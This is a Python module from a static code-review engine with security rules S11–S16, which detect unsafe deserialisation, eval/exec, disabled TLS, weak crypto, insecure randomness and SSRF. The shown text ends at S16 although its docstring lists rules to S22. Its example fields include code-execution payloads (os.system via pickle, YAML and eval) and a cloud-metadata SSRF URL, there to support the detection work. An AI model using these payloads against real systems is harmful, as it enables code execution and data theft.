"""Security rules S11-S22: dangerous Python APIs found by their full name, with user-input taint where it matters.

WHAT:       S11 unsafe deserialisation · S12 eval / exec / compile · S13 TLS verification off · S14 weak hash /
            cipher · S15 `random` for secrets · S16 SSRF · S17 open redirect · S18 unsafe XML parser · S19 JWT
            without verification · S20 template auto-escape off / Markup of user input · S21 archive extraction
            without a filter · S22 tempfile.mktemp.
            Taint rules (S11, S12, S16, S17, S18, S20 Markup) block when route input reaches the call (chain
            SOURCE → lines → SINK) and, for S11 / S12 / S18, warn when the call takes data of unknown origin.
WHY:        Code standard spec STD-002 G1 (approved 07/12/2026): rule ideas and API lists learnt from Bandit
            (Apache-2.0) and CodeQL Python queries (MIT); the algorithms are this engine's own (see
            THIRD_PARTY_NOTICES.md). Calls are matched by full dotted name through imports.qualname(), so a renamed
            import is still found and a local function with the same short name is not blamed.
RUNS WHEN:  engine.review(), per changed non-test Python file; only calls on added lines (taint findings: sinks in
            functions that touch an added line, like S3 / S5P).
AFFECTS:    Nothing on disk.
CAUTION:    Static and intraprocedural. Calls through variables (`f = pickle.loads`), getattr() or methods of
            objects whose type is unknown (`session.get(..., verify=False)` is the one exception, see S13) are not
            resolved: the rule stays quiet (spec A0, never guess). Secret names (S14, S15) come from the config
            pattern crypto_secret_pattern, which is ASSUMED until the history backtest.
CHANGED:    2026-12-07 · LilCheesy · code standard phase 4 · new
"""
from __future__ import annotations

import ast
import re
from dataclasses import replace
from typing import Dict, List, Optional, Set

from . import imports
from .core import BLOCK, SUSPECT, WARN, ChangedFile, Context, Evidence, Finding, RuleBase, with_severity
from .rules_taint import TaintRule, _calls_in, changed_functions, user_seeds, user_source
from .taint import Taint, TaintEngine, call_name

HTTP_VERBS = ("get", "post", "put", "patch", "delete", "head", "options", "request", "Client", "AsyncClient",
              "Session")


def _code(f: ChangedFile, line: int) -> str:
    """WHAT:       the stripped source text of a line ("" outside the file).
    WHY:          every evidence step quotes the real line.
    RUNS WHEN:    building findings.
    PARAMS:       f: changed file; line: 1-based line.
    RETURNS:      text.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return f.lines[line - 1].strip() if 0 < line <= len(f.lines) else ""


def _added_calls(f: ChangedFile) -> List[ast.Call]:
    """WHAT:       calls that start on an added line, in source order.
    WHY:          spec AC-02: only changed code is judged.
    RUNS WHEN:    every rule of this module.
    PARAMS:       f: parsed changed file.
    RETURNS:      call nodes.
    TEST:         tests/test_review_rules_phase4_security.py::test_s22_mktemp_blocks_mkstemp_quiet
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    calls = [n for n in ast.walk(f.tree) if isinstance(n, ast.Call) and n.lineno in f.added]
    return sorted(calls, key=lambda n: (n.lineno, n.col_offset))


def _kw(call: ast.Call, name: str) -> Optional[ast.AST]:
    """WHAT:       the value of keyword `name` of a call, or None when not given.
    WHY:          most rules hinge on one keyword (verify, Loader, autoescape, filter …).
    RUNS WHEN:    rule checks.
    PARAMS:       call: call node; name: keyword.
    RETURNS:      expression or None.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return next((k.value for k in call.keywords if k.arg == name), None)


def _is_const(node: Optional[ast.AST], value: object) -> bool:
    """WHAT:       True when node is the literal `value` (False, True, a string …).
    WHY:          `verify=False` blocks, `verify=flag` only warns: the literal is the proof.
    RUNS WHEN:    rule checks.
    PARAMS:       node: expression or None; value: the literal to compare with.
    RETURNS:      bool.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return isinstance(node, ast.Constant) and type(node.value) is type(value) and node.value == value


def _first_arg(call: ast.Call, keywords: tuple = ()) -> List[ast.AST]:
    """WHAT:       the first positional argument, or the first of `keywords` given by name; [] when none.
    WHY:          the data / URL a dangerous call works on is its first argument in every API judged here.
    RUNS WHEN:    taint sink collectors.
    PARAMS:       call: call node; keywords: names the same argument can be passed as.
    RETURNS:      zero or one expression.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    if call.args and not isinstance(call.args[0], ast.Starred):
        return [call.args[0]]
    return [k.value for k in call.keywords if k.arg in keywords][:1]


def _secret_name(name: str, cfg: dict) -> bool:
    """WHAT:       True when a variable / function name says it holds a secret (password, token, otp …).
    WHY:          S14 / S15 block only where the value protects something; a cache key may use md5.
    RUNS WHEN:    S14, S15.
    PARAMS:       name: identifier; cfg: config (crypto_secret_pattern, crypto_secret_exclude).
    RETURNS:      bool.
    CAUTION:      Name-based: a secret stored under a neutral name is missed (WARN for S14, quiet for S15).
    TEST:         tests/test_review_rules_phase4_security.py::test_s14_md5_for_cache_key_warns_and_usedforsecurity_false_quiet
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return bool(re.search(cfg["crypto_secret_pattern"], name)) and not re.search(cfg["crypto_secret_exclude"], name)


def _owners(tree: ast.AST) -> Dict[int, ast.stmt]:
    """WHAT:       for every call, the innermost statement that contains it (keyed by id of the call node).
    WHY:          S14 needs to know where a hash result goes (assignment target / return / keyword).
    RUNS WHEN:    S14, once per file.
    PARAMS:       tree: parsed module.
    RETURNS:      {id(call): statement}.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    out: Dict[int, ast.stmt] = {}
    for s in ast.walk(tree):  # breadth first: inner statements come later and overwrite outer ones
        if isinstance(s, ast.stmt):
            for n in ast.walk(s):
                if isinstance(n, ast.Call):
                    out[id(n)] = s
    return out


def _functions(tree: ast.AST) -> Dict[int, str]:
    """WHAT:       for every statement, the name of the innermost function around it (keyed by id of the node).
    WHY:          `def make_otp(): return random.randint(…)` — the function name says the value is a secret.
    RUNS WHEN:    S14, S15, once per file.
    PARAMS:       tree: parsed module.
    RETURNS:      {id(statement): function name}.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    out: Dict[int, str] = {}
    for fn in ast.walk(tree):
        if isinstance(fn, (ast.FunctionDef, ast.AsyncFunctionDef)):
            for n in ast.walk(fn):
                if n is not fn:
                    out[id(n)] = fn.name
    return out


def _target_names(s: ast.stmt, call: ast.AST, fn_of: Dict[int, str]) -> List[str]:
    """WHAT:       the names a call's value goes into within its statement: assignment targets, the keyword it is
                  passed as, or the enclosing function's name for a return.
    WHY:          S14 / S15 judge by the name of the destination (spec STD-002 S14, S15).
    RUNS WHEN:    S14, S15.
    PARAMS:       s: the statement; call: the node inside it; fn_of: _functions() of the file.
    RETURNS:      names (attributes and constant subscripts give their last part).
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    names = _assigned_names(s) + ([fn_of.get(id(s), "")] if isinstance(s, ast.Return) else [])
    names += [k.arg for n in ast.walk(s) if isinstance(n, ast.Call) for k in n.keywords
              if k.arg and any(x is call for x in ast.walk(k.value))]
    return [n for n in names if n]


def _assigned_names(s: ast.stmt) -> List[str]:
    """WHAT:       the names an assignment writes: variables, attribute names, constant subscript keys.
    WHY:          keeps _target_names() under the complexity limit (spec C7).
    RUNS WHEN:    _target_names().
    PARAMS:       s: statement (non-assignments give []).
    RETURNS:      names, possibly with "" for parts that have none.
    TEST:         tests/test_review_rules_phase4_security.py::test_s14_md5_of_password_blocks
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    targets = s.targets if isinstance(s, ast.Assign) else [s.target] if isinstance(s, (ast.AnnAssign, ast.AugAssign)) \
        else []
    out: List[str] = []
    for n in (n for t in targets for n in ast.walk(t)):
        out.append(getattr(n, "id", None) or getattr(n, "attr", None) or "")
        if isinstance(n, ast.Subscript) and isinstance(n.slice, ast.Constant):
            out.append(str(n.slice.value))
    return out


class _ApiRule(RuleBase):
    """WHAT:       base of the non-taint rules: resolves every added call to its full name and asks check().
    WHY:          one shape for S13, S14, S19, S21, S22 (spec STD-002 G1).
    RUNS WHEN:    engine.review(), per changed non-test Python file.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    group = "S"

    def applies(self, f: ChangedFile, ctx: Context) -> bool:
        return f.kind == "python" and not f.is_test and f.tree is not None

    def detect(self, f: ChangedFile, ctx: Context) -> List[Finding]:
        tbl = imports.import_table(f.tree)
        out: List[Finding] = []
        for call in _added_calls(f):
            out += self.check(f, ctx, call, imports.qualname(call, tbl, call.lineno), tbl)
        return out

    def check(self, f: ChangedFile, ctx: Context, call: ast.Call, name: str, tbl: imports.ImportTable) -> List[Finding]:
        """WHAT:       findings for one added call (default: none).
        WHY:          the rule-specific part of S13 / S19 / S21 / S22 (spec STD-002 G1).
        RUNS WHEN:    detect(), per added call.
        PARAMS:       f: file; ctx: context; call: the call; name: its full name ("" = unknown); tbl: import table.
        RETURNS:      findings.
        TEST:         tests/test_review_rules_phase4_security.py::test_s22_mktemp_blocks_mkstemp_quiet
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        return []

    def one(self, f: ChangedFile, line: int, why: str, fix: str, severity: str = BLOCK) -> Finding:
        """WHAT:       a one-step finding (the dangerous line itself is the proof).
        WHY:          for API misuse the call and its literal arguments are the whole evidence.
        RUNS WHEN:    check().
        PARAMS:       f: file; line: line; why: harm; fix: remedy; severity: BLOCK | WARN.
        RETURNS:      the finding.
        TEST:         tests/test_review_rules_phase4_security.py::test_s13_verify_false_blocks
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        found = self.make(f.path, line, [Evidence(1, f.path, line, _code(f, line), "SINK")], why, fix, self.counter)
        return found if severity == BLOCK else with_severity(found, severity)

    counter: Optional[str] = None


class _TaintApiRule(TaintRule):
    """WHAT:       base of the taint rules of this module: sinks are calls matched by full name; route input that
                  reaches the sink's data argument blocks with the chain; a matching call on an added line that
                  did not block gets plain() (default: WARN when warn_untainted, else nothing).
    WHY:          S11 / S12 / S16 / S17 / S18 / S20 (spec STD-002: "BLOCK nếu dữ liệu từ người dùng, WARN nếu
                  không rõ nguồn").
    RUNS WHEN:    engine.review(), per changed non-test Python file.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    warn_untainted = True
    arg_keywords: tuple = ()

    def detect(self, f: ChangedFile, ctx: Context) -> List[Finding]:
        tbl = imports.import_table(f.tree)
        out: List[Finding] = []
        blocked: Set[int] = set()
        for fn in changed_functions(f):
            out += self._tainted(f, fn, ctx, tbl, blocked)
        for call in _added_calls(f):
            name = imports.qualname(call, tbl, call.lineno)
            if id(call) not in blocked and self.match(call, name, ctx):
                out += self.plain(f, call, name, ctx)
        return out

    def _tainted(self, f: ChangedFile, fn: ast.AST, ctx: Context, tbl: imports.ImportTable,
                 blocked: Set[int]) -> List[Finding]:
        """WHAT:       taint findings of one function; records the calls it reported in `blocked`.
        WHY:          a call that already blocks with a chain must not also warn.
        RUNS WHEN:    detect(), per changed function.
        PARAMS:       f: changed file; fn: function node; ctx: run context; tbl: import table of the file;
                      blocked: ids of reported calls.
        RETURNS:      findings.
        AFFECTS:      blocked.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        eng = TaintEngine(fn, user_source, self.sanitizers(ctx), user_seeds(fn, ctx.config), False,
                          set(ctx.config["taint_pass_calls"]))
        states = eng.run()
        out: List[Finding] = []
        for node, s in sorted(eng.graph.stmt.items()):
            for call in (_calls_in(s) if s is not None else []):
                name = imports.qualname(call, tbl, call.lineno)
                t = self._first_taint(eng, call, name, ctx, states.get(node, {}))
                if t is not None:
                    blocked.add(id(call))
                    out.append(self.on_taint(f, fn, s, call, t))
        return out

    def _first_taint(self, eng: TaintEngine, call: ast.Call, name: str, ctx: Context,
                     state: Dict[str, Taint]) -> Optional[Taint]:
        """WHAT:       the taint of the first data argument of a matching call, or None.
        WHY:          keeps _tainted() short (spec C7).
        RUNS WHEN:    _tainted().
        PARAMS:       eng: engine; call: call; name: full name; ctx: context; state: taint state before the statement.
        RETURNS:      Taint or None.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        if not self.match(call, name, ctx):
            return None
        return next((t for t in (eng.taint_of(a, state) for a in self.sink_args(call)) if t is not None), None)

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        """WHAT:       True when the call is this rule's dangerous API (default: never).
        WHY:          each taint rule names its own dangerous APIs (spec STD-002 G1).
        RUNS WHEN:    detect().
        PARAMS:       call: call; name: full name ("" = unknown); ctx: context.
        RETURNS:      bool.
        TEST:         tests/test_review_rules_phase4_security.py::test_s11_renamed_import_still_found
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        return False

    def sink_args(self, call: ast.Call) -> List[ast.AST]:
        """WHAT:       the arguments that carry the data (default: the first one, or arg_keywords by name).
        WHY:          a user value in another argument (a timeout, a mode) is not the attack.
        RUNS WHEN:    _first_taint().
        PARAMS:       call: call.
        RETURNS:      expressions.
        TEST:         tests/test_review_rules_phase4_security.py::test_s16_full_url_from_user_blocks
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        return _first_arg(call, self.arg_keywords)

    def on_taint(self, f: ChangedFile, fn: ast.AST, s: ast.stmt, call: ast.Call, t: Taint) -> Finding:
        """WHAT:       the finding for a tainted sink (default: BLOCK with the chain).
        WHY:          S16 lowers it when the host part is a constant.
        RUNS WHEN:    _tainted().
        PARAMS:       f: file; fn: function; s: statement; call: sink call; t: taint.
        RETURNS:      finding.
        TEST:         tests/test_review_rules_phase4_security.py::test_s11_pickle_of_request_body_blocks_with_chain
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        return self.report(f, s, t, f"`{_shown(call)}()`")

    def plain(self, f: ChangedFile, call: ast.Call, name: str, ctx: Context) -> List[Finding]:
        """WHAT:       findings for a matching call that did not block (default: WARN SURE when warn_untainted).
        WHY:          the API is dangerous whatever its data; unknown origin means a person must look.
        RUNS WHEN:    detect(), per added matching call not already blocked.
        PARAMS:       f: file; call: call; name: full name; ctx: context.
        RETURNS:      findings.
        TEST:         tests/test_review_rules_phase4_security.py::test_s11_pickle_of_unknown_data_warns
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        if not self.warn_untainted or not self.sink_args(call):
            return []
        why = f"`{name or _shown(call)}` on data of unknown origin: {self.harm}"
        ev = [Evidence(1, f.path, call.lineno, _code(f, call.lineno), "SINK")]
        return [with_severity(self.make(f.path, call.lineno, ev, why, self.fix_text, self.counter), WARN)]


def _shown(call: ast.Call) -> str:
    """WHAT:       a short printable name of a call (`yaml.load`, `eval`, `extractall`).
    WHY:          "why" texts name the call the reader sees in the code.
    RUNS WHEN:    building findings.
    PARAMS:       call: call node.
    RETURNS:      text.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return imports._dotted(call.func) or call_name(call)


# ---------------------------------------------------------------- S11

class UnsafeDeserialize(_TaintApiRule):
    """WHAT:       S11 — pickle / dill / shelve / jsonpickle / marshal / pandas.read_pickle / torch.load and yaml.load
                  without a safe Loader.
    WHY:          spec STD-002 S11 (CWE-502; Bandit B301 / B506, CodeQL py/unsafe-deserialization): loading these
                  formats runs code chosen by whoever wrote the bytes.
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S11"
    asvs = ("v5.0.0-1.5.2",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "no unsafe deserialisation (pickle, yaml.load without SafeLoader, torch.load without weights_only)"
    algorithm = "full-name match (import resolver) + taint (worklist): user input → data argument of a loader"
    standard = "CWE-502 (Bandit B301, B506; CodeQL py/unsafe-deserialization)"
    harm = "loading pickle-like data runs any code its author put in it."
    fix_text = ("Use a data-only format (json, yaml.safe_load, torch.load(weights_only=True)); if pickle is "
                "unavoidable, sign the bytes (hmac) and check the signature before loading.")
    counter = "a pickle whose __reduce__ returns (os.system, ('id',))"
    arg_keywords = ("data", "stream", "file", "path", "f")

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        if name not in ctx.config["unsafe_deserializers"]:
            return False
        if name == "torch.load":
            return not _is_const(_kw(call, "weights_only"), True)
        return not (name.startswith("yaml.") and _safe_loader(call, ctx))

    def plain(self, f: ChangedFile, call: ast.Call, name: str, ctx: Context) -> List[Finding]:
        if not name.startswith("yaml."):
            return super().plain(f, call, name, ctx)
        why = (f"`{name}` without a safe Loader builds any Python object the YAML names (`!!python/object`): "
               "it runs code from the file whatever the file's origin.")
        ev = [Evidence(1, f.path, call.lineno, _code(f, call.lineno), "SINK")]
        return [self.make(f.path, call.lineno, ev, why, "Use yaml.safe_load(), or Loader=yaml.SafeLoader.",
                          "!!python/object/apply:os.system ['id']")]


def _safe_loader(call: ast.Call, ctx: Context) -> bool:
    """WHAT:       True when a yaml call passes a safe Loader (keyword Loader / second argument).
    WHY:          yaml.load(x, Loader=yaml.SafeLoader) is the safe form (spec STD-002 S11).
    RUNS WHEN:    S11.
    PARAMS:       call: yaml call; ctx: context (yaml_safe_loaders).
    RETURNS:      bool.
    TEST:         tests/test_review_rules_phase4_security.py::test_s11_safe_loaders_are_quiet
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    loader = _kw(call, "Loader") or (call.args[1] if len(call.args) > 1 else None)
    last = getattr(loader, "attr", None) or getattr(loader, "id", None)
    return last in ctx.config["yaml_safe_loaders"]


# ---------------------------------------------------------------- S12

class EvalExec(_TaintApiRule):
    """WHAT:       S12 — eval / exec / compile of anything but a constant string.
    WHY:          spec STD-002 S12 (CWE-95; Bandit B307 / B102, CodeQL py/code-injection).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S12"
    asvs = ("v5.0.0-1.3.2",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "no eval / exec / compile of non-constant code"
    algorithm = "builtin-name match (not shadowed by an import) + taint (worklist): user input → code argument"
    standard = "CWE-95 (CWE-94; Bandit B102, B307; CodeQL py/code-injection)"
    harm = "the string is run as Python with the program's rights."
    fix_text = "Parse data with ast.literal_eval / json.loads, or map allowed names to functions in a dict."
    counter = "expr = \"__import__('os').system('id')\""
    arg_keywords = ("source", "expression")

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        builtin = name.startswith("builtins.") or (not name and imports.builtin_name(call) != "")
        last = name.split(".")[-1] if name else imports.builtin_name(call)
        args = self.sink_args(call)
        return builtin and last in ("eval", "exec", "compile") and bool(args) and not _is_text_const(args[0])


def _is_text_const(node: ast.AST) -> bool:
    """WHAT:       True for a string / bytes literal.
    WHY:          eval('1 + 1') runs no outside text (spec STD-002 S12: constant stays quiet).
    RUNS WHEN:    S12.
    PARAMS:       node: expression.
    RETURNS:      bool.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    return isinstance(node, ast.Constant) and isinstance(node.value, (str, bytes))


# ---------------------------------------------------------------- S13

class TlsOff(_ApiRule):
    """WHAT:       S13 — verify=False, ssl._create_unverified_context(), check_hostname = False, verify_mode =
                  CERT_NONE on added lines; verify=<variable> to a known HTTP client warns.
    WHY:          spec STD-002 S13 (CWE-295; Bandit B501 / B323, CodeQL py/request-without-cert-validation).
    RUNS WHEN:    engine.review().
    CAUTION:      verify=False literal also blocks on calls whose receiver is unknown when the method is an HTTP
                  verb (`session.get(…, verify=False)`): the literal is the proof, the client type is not needed.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S13"
    asvs = ("v5.0.0-12.3.2",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "TLS certificates and host names are always verified"
    algorithm = "full-name match + literal keyword / assignment check (verify, check_hostname, verify_mode)"
    standard = "CWE-295 (Bandit B501, B323; CodeQL py/request-without-cert-validation)"
    HARM = "anyone on the network path can pose as the server and read or change the traffic."
    FIX = "Remove verify=False; to trust a private CA pass verify='/path/ca.pem' (or ssl.create_default_context())."

    def detect(self, f: ChangedFile, ctx: Context) -> List[Finding]:
        out = super().detect(f, ctx)
        for s in (n for n in ast.walk(f.tree) if isinstance(n, ast.Assign) and n.lineno in f.added):
            if any(_ssl_off(t, s.value) for t in s.targets):
                out.append(self.one(f, s.lineno, f"TLS check switched off by assignment: {self.HARM}", self.FIX))
        return out

    def check(self, f: ChangedFile, ctx: Context, call: ast.Call, name: str, tbl: imports.ImportTable) -> List[Finding]:
        if name == "ssl._create_unverified_context":
            return [self.one(f, call.lineno, f"`{name}()` makes a context that checks nothing: {self.HARM}", self.FIX)]
        verify = _kw(call, "verify")
        if verify is None:
            return []
        known = name.split(".")[0] in ctx.config["tls_client_roots"]
        if _is_const(verify, False) and (known or (not name and call_name(call) in HTTP_VERBS)):
            return [self.one(f, call.lineno, f"`verify=False`: {self.HARM}", self.FIX)]
        if known and not isinstance(verify, ast.Constant):
            return [self.one(f, call.lineno, f"`verify=` takes a variable that may be False: {self.HARM}", self.FIX,
                             WARN)]
        return []


def _ssl_off(target: ast.AST, value: ast.AST) -> bool:
    """WHAT:       True for `x.check_hostname = False` and `x.verify_mode = ssl.CERT_NONE`.
    WHY:          these assignments switch the TLS check off on an existing context.
    RUNS WHEN:    S13.
    PARAMS:       target: assignment target; value: assigned value.
    RETURNS:      bool.
    TEST:         tests/test_review_rules_phase4_security.py::test_s13_unverified_context_and_cert_none_block
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    attr = getattr(target, "attr", "")
    cert_none = (getattr(value, "attr", None) or getattr(value, "id", None)) == "CERT_NONE"
    return (attr == "check_hostname" and _is_const(value, False)) or (attr == "verify_mode" and cert_none)


# ---------------------------------------------------------------- S14

class WeakCrypto(_ApiRule):
    """WHAT:       S14 — weak ciphers / ECB mode block; md5 / sha1 block when the result goes into a secret-named
                  place, warn otherwise; usedforsecurity=False is quiet.
    WHY:          spec STD-002 S14 (CWE-327 / CWE-328; Bandit B303 / B304 / B305 / B324, CodeQL
                  py/weak-cryptographic-algorithm, py/weak-sensitive-data-hashing).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S14"
    asvs = ("v5.0.0-11.4.1",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "no weak hash for secrets, no weak cipher or ECB mode"
    algorithm = "full-name match + destination name (assignment / keyword / function) against crypto_secret_pattern"
    standard = "CWE-327 (CWE-328; Bandit B303, B304, B305, B324; CodeQL py/weak-sensitive-data-hashing)"

    def detect(self, f: ChangedFile, ctx: Context) -> List[Finding]:
        owners, fns = _owners(f.tree), _functions(f.tree)
        tbl = imports.import_table(f.tree)
        out: List[Finding] = []
        for call in _added_calls(f):
            name = imports.qualname(call, tbl, call.lineno)
            if self._weak_cipher(call, name, ctx):
                out.append(self.one(f, call.lineno, f"`{_shown(call)}` is a broken cipher or mode: equal blocks "
                                    "show as equal ciphertext and keys can be recovered.",
                                    "Use AES-GCM or ChaCha20-Poly1305 (cryptography AEAD classes)."))
            elif self._weak_hash(call, name, ctx):
                s = owners.get(id(call))
                dest = [n for n in (_target_names(s, call, fns) if s else []) if _secret_name(n, ctx.config)]
                out.append(self._hash_finding(f, call, dest))
        return out

    def _hash_finding(self, f: ChangedFile, call: ast.Call, dest: List[str]) -> Finding:
        """WHAT:       BLOCK when the weak hash feeds a secret-named destination, else WARN.
        WHY:          md5 of a password is crackable; md5 for an etag is fine but should say usedforsecurity=False.
        RUNS WHEN:    detect().
        PARAMS:       f: file; call: hash call; dest: secret-looking destination names.
        RETURNS:      finding.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        fix = ("For passwords use hashlib.scrypt / argon2 / bcrypt; for tokens use hashlib.sha256 / hmac; for "
               "non-security ids pass usedforsecurity=False.")
        if dest:
            return self.one(f, call.lineno, f"weak hash `{_shown(call)}` protects `{dest[0]}`: collisions and fast "
                            "brute force recover or forge it.", fix)
        return self.one(f, call.lineno, f"weak hash `{_shown(call)}`: fine for cache ids only — say so with "
                        "usedforsecurity=False.", fix, WARN)

    @staticmethod
    def _weak_cipher(call: ast.Call, name: str, ctx: Context) -> bool:
        """WHAT:       True for a weak cipher / ECB constructor, or a `.new(…, MODE_ECB)` call.
        WHY:          these are broken whatever the data.
        RUNS WHEN:    detect().
        PARAMS:       call: the call; name: its full name; ctx: context (weak_* lists).
        RETURNS:      bool.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        ecb = name.endswith(".new") and any(getattr(a, "attr", "") == "MODE_ECB" for a in call.args)
        return name in ctx.config["weak_ciphers"] or ecb

    @staticmethod
    def _weak_hash(call: ast.Call, name: str, ctx: Context) -> bool:
        """WHAT:       True for md5 / sha1 (direct or hashlib.new('md5')) without usedforsecurity=False.
        WHY:          spec STD-002 S14.
        RUNS WHEN:    detect().
        PARAMS:       call: the call; name: its full name; ctx: context (weak_* lists).
        RETURNS:      bool.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        if _is_const(_kw(call, "usedforsecurity"), False):
            return False
        first = call.args[0] if call.args else _kw(call, "name")
        by_name = name == "hashlib.new" and isinstance(first, ast.Constant) and \
            str(first.value).lower() in ctx.config["weak_hash_names"]
        return name in ctx.config["weak_hashes"] or by_name


# ---------------------------------------------------------------- S15

class RandomSecret(_ApiRule):
    """WHAT:       S15 — a value from the `random` module stored in a secret-named variable or returned by a
                  secret-named function.
    WHY:          spec STD-002 S15 (CWE-338 / CWE-330; Bandit B311, CodeQL py/insecure-randomness): `random` is
                  predictable from a few outputs; secrets need the `secrets` module.
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S15"
    asvs = ("v5.0.0-11.5.1",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "secrets come from the secrets module, never from random"
    algorithm = "full-name match random.* inside an assignment / return whose destination name looks secret"
    standard = "CWE-338 (CWE-330; Bandit B311; CodeQL py/insecure-randomness)"

    def detect(self, f: ChangedFile, ctx: Context) -> List[Finding]:
        tbl, fns, out = imports.import_table(f.tree), _functions(f.tree), []
        kinds = (ast.Assign, ast.AnnAssign, ast.AugAssign, ast.Return)
        for s in sorted((n for n in ast.walk(f.tree) if isinstance(n, kinds) and n.lineno in f.added),
                        key=lambda n: n.lineno):
            rnd = next((c for c in ast.walk(s) if isinstance(c, ast.Call) and self._random(c, tbl, ctx)), None)
            dest = [n for n in _target_names(s, s, fns) if _secret_name(n, ctx.config)] if rnd else []
            if dest:
                ev = [Evidence(1, f.path, rnd.lineno, _code(f, rnd.lineno), "SOURCE"),
                      Evidence(2, f.path, s.lineno, _code(f, s.lineno), "SINK")]
                why = (f"`{_shown(rnd)}` (predictable) becomes `{dest[0]}`: an attacker who sees a few outputs "
                       "can compute the next ones.")
                out.append(self.make(f.path, s.lineno, ev, why, "Use secrets.token_hex / token_urlsafe / "
                                     "secrets.choice / secrets.randbelow."))
        return out

    @staticmethod
    def _random(call: ast.Call, tbl: imports.ImportTable, ctx: Context) -> bool:
        """WHAT:       True for random.<value call> (random, randint, choice …), not random.SystemRandom.
        WHY:          only value-producing calls of the predictable generator matter.
        RUNS WHEN:    detect().
        PARAMS:       call: the call; tbl: import table; ctx: context (random_value_calls).
        RETURNS:      bool.
        CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
        parts = imports.qualname(call, tbl, call.lineno).split(".")
        return len(parts) == 2 and parts[0] == "random" and parts[1] in ctx.config["random_value_calls"]


# ---------------------------------------------------------------- S16

class Ssrf(_TaintApiRule):
    """WHAT:       S16 — user input reaches the URL of an outgoing request. Whole URL from the user blocks (SURE);
                  user text after a constant scheme + host only warns (SUSPECT: the path can still reach other
                  endpoints of that host).
    WHY:          spec STD-002 S16 (CWE-918; CodeQL py/full-ssrf, py/partial-ssrf).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S16"
    asvs = ("v5.0.0-1.3.6",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "outgoing request URLs are not chosen by the user"
    algorithm = "taint (worklist): user input → URL argument of network_calls; constant scheme+host prefix → SUSPECT"
    standard = "CWE-918 (CodeQL py/full-ssrf, py/partial-ssrf)"
    harm = "the server fetches any address the user names, including internal services and cloud metadata."
    fix_text = "Build the URL from a fixed base and an allow-listed path, or validate it with a url_sanitizers call."
    counter = "url = 'http://169.254.169.254/latest/meta-data/'"
    warn_untainted = False
    arg_keywords = ("url",)

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        net = ctx.config["network_calls"]
        root, last = name.split(".")[0], name.split(".")[-1]
        return bool(name) and (last == "urlopen" or (root in net and last in net[root]))

    def sink_args(self, call: ast.Call) -> List[ast.AST]:
        if call_name(call) == "request" and len(call.args) > 1:  # request(method, url)
            return [call.args[1]]
        return _first_arg(call, self.arg_keywords)

    def sanitizers(self, ctx: Context) -> Set[str]:
        return set(ctx.config["url_sanitizers"])

